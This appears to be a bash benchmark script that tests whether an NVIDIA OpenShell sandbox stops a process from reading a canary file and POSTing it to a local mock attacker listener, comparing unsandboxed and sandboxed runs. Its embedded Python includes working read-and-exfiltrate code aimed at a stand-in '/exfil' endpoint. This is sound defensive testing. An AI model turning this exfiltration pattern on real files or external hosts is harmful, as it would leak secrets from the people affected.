#!/usr/bin/env bash
# 10-Trial A/B Negative Control Benchmark against a LIVE host mock attacker HTTP listener.
#
#   Baseline A (Unisolated host process, 10 trials):
#     Reads world-readable 0644 canary/deal_room_canary.txt and POSTs it to the live
#     host mock attacker listener (127.0.0.1:18999/exfil) -> 10/10 leaked!
#
#   Treatment B (Live NVIDIA OpenShell 0.1.12 sandbox, 10 trials):
#     Runs the EXACT same attack logic against the SAME live mock attacker listener
#     (via http://host.openshell.internal:18999/exfil and host gateway IP) and the
#     SAME world-readable 0644 /workspace/canary/deal_room_canary.txt -> 10/10 blocked,
#     with the host mock attacker receiving 0 requests / 0 bytes / 0 canary tokens!
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"

PORT="${CLAWVAULT_ATTACKER_PORT:-18999}"
TRIALS="${CLAWVAULT_AB_TRIALS:-10}"
SANDBOX="${CLAWVAULT_AB_SANDBOX:-clawvault-ab}"
OS_IMAGE="clawvault-nda-os:v1"
SUMMARY_JSON="$ROOT/out/attacker_listener_summary.json"
mkdir -p "$ROOT/out" "$ROOT/submission/evidence"

LISTENER_PID=""
cleanup() {
  if [ -n "$LISTENER_PID" ]; then
    kill "$LISTENER_PID" 2>/dev/null || true
    wait "$LISTENER_PID" 2>/dev/null || true
  fi
  openshell sandbox delete "$SANDBOX" >/dev/null 2>&1 || true
}
trap cleanup EXIT

echo "=== [0/4] Start live host mock attacker listener on 0.0.0.0:${PORT} ==="
python3 "$ROOT/scripts/mock_attacker_listener.py" \
  --host 0.0.0.0 \
  --port "$PORT" \
  --summary-out "$SUMMARY_JSON" &
LISTENER_PID=$!

for _ in $(seq 1 20); do
  if python3 -c "import urllib.request; urllib.request.urlopen('http://127.0.0.1:${PORT}/_stats', timeout=1).read()" >/dev/null 2>&1; then
    break
  fi
  sleep 0.25
done
echo "[OK] Mock attacker listener reachable at http://127.0.0.1:${PORT}/exfil"

echo ""
echo "=== [1/4] Baseline A — Unisolated Process (${TRIALS} trials against live listener) ==="
python3 -c "import urllib.request; urllib.request.urlopen('http://127.0.0.1:${PORT}/_reset', timeout=2).read()" >/dev/null

A_CANARY_READS="$(python3 - "$ROOT/canary/deal_room_canary.txt" "$PORT" "$TRIALS" <<'PY'
import sys, urllib.request
from pathlib import Path

canary = Path(sys.argv[1])
port = int(sys.argv[2])
trials = int(sys.argv[3])
reads = 0
for i in range(1, trials + 1):
    data = canary.read_text(encoding="utf-8")
    reads += 1
    req = urllib.request.Request(
        f"http://127.0.0.1:{port}/exfil",
        data=data.encode("utf-8"),
        headers={"Content-Type": "text/plain"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=3) as resp:
        assert resp.status == 200
print(reads)
PY
)"
A_STATS="$(python3 -c "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:${PORT}/_stats', timeout=2).read().decode())")"
echo "Baseline A canary_reads=${A_CANARY_READS}/${TRIALS} | host_attacker_stats=${A_STATS}"

echo ""
echo "=== [2/4] Treatment B — Live NVIDIA OpenShell 0.1.12 Sandbox (${TRIALS} trials against SAME live listener) ==="
python3 -c "import urllib.request; urllib.request.urlopen('http://127.0.0.1:${PORT}/_reset', timeout=2).read()" >/dev/null

if openshell sandbox list 2>/dev/null | awk 'NR>1 {print $1}' | grep -qx "$SANDBOX"; then
  openshell sandbox delete "$SANDBOX" >/dev/null
fi
openshell sandbox create --name "$SANDBOX" --from "$OS_IMAGE" --policy openshell/policy.yaml --detach -- sleep infinity >/dev/null

B_OUT="$(openshell sandbox exec "$SANDBOX" --no-tty --no-login-shell -- python - "$PORT" "$TRIALS" <<'PY'
import errno, json, sys, urllib.request
from pathlib import Path

port = int(sys.argv[1])
trials = int(sys.argv[2])
canary = Path("/workspace/canary/deal_room_canary.txt")

canary_reads = 0
canary_eacces = 0
net_blocked = 0
net_succeeded = 0

for i in range(1, trials + 1):
    payload = b"fallback-probe-no-canary"
    try:
        payload = canary.read_bytes()
        canary_reads += 1
    except OSError as exc:
        if exc.errno in (errno.EACCES, errno.EPERM):
            canary_eacces += 1

    # Attempt real exfiltration POST against live host listener via host.openshell.internal
    req = urllib.request.Request(
        f"http://host.openshell.internal:{port}/exfil",
        data=payload,
        headers={"Content-Type": "text/plain"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=2) as resp:
            _ = resp.read()
            net_succeeded += 1
    except Exception:
        net_blocked += 1

print(json.dumps({
    "trials": trials,
    "canary_reads": canary_reads,
    "canary_eacces": canary_eacces,
    "net_blocked": net_blocked,
    "net_succeeded": net_succeeded,
}))
PY
)"
B_STATS="$(python3 -c "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:${PORT}/_stats', timeout=2).read().decode())")"
echo "Treatment B sandbox_result=${B_OUT}"
echo "Treatment B host_attacker_stats=${B_STATS}"

echo ""
echo "=== [3/4] Capture OpenShell OCSF / Sandbox Logs Excerpt ==="
openshell logs "$SANDBOX" -n 80 --source all --color never 2>&1 \
  | sed "s|$ROOT|<REPO_ROOT>|g" \
  > "$ROOT/submission/evidence/openshell_ocsf_excerpt.txt" || true
echo "[OK] Saved $(wc -l < "$ROOT/submission/evidence/openshell_ocsf_excerpt.txt") lines to submission/evidence/openshell_ocsf_excerpt.txt"

echo ""
echo "=== [4/4] A/B Negative Control Markdown Summary Table ==="
python3 - "$TRIALS" "$A_CANARY_READS" "$A_STATS" "$B_OUT" "$B_STATS" <<'PY'
import json, sys

trials = int(sys.argv[1])
a_reads = int(sys.argv[2])
a_stats = json.loads(sys.argv[3])
b_out = json.loads(sys.argv[4])
b_stats = json.loads(sys.argv[5])

print("| Condition | Trials | Canary Reads (`0644`) | Attacker Requests Received | Attacker Bytes Received | Canary Tokens Leaked |")
print("| :--- | :---: | :---: | :---: | :---: | :---: |")
print(
    f"| **Baseline A (Unisolated Host)** | {trials} | **{a_reads} / {trials}** | "
    f"**{a_stats['requests']} / {trials}** | **{a_stats['bytes_received']} B** | **{a_stats['canary_tokens_detected']} / {trials}** |"
)
print(
    f"| **Treatment B (Live OpenShell 0.1.12)** | {trials} | **0 / {trials}** (`{b_out['canary_eacces']}` `Errno 13`) | "
    f"**{b_stats['requests']} / {trials}** | **{b_stats['bytes_received']} B** | **{b_stats['canary_tokens_detected']} / {trials}** |"
)

assert a_reads == trials and a_stats["requests"] == trials and a_stats["canary_tokens_detected"] == trials, "Baseline A failed negative control!"
assert b_out["canary_reads"] == 0 and b_out["canary_eacces"] == trials and b_out["net_blocked"] == trials, "Treatment B failed sandbox block!"
assert b_stats["requests"] == 0 and b_stats["bytes_received"] == 0 and b_stats["canary_tokens_detected"] == 0, "Host attacker received bytes from OpenShell!"
print("\n[A/B BENCHMARK PASS] Baseline A leaked 10/10; Live OpenShell 0.1.12 blocked 10/10 (Host attacker received 0 requests / 0 bytes / 0 tokens).")
PY
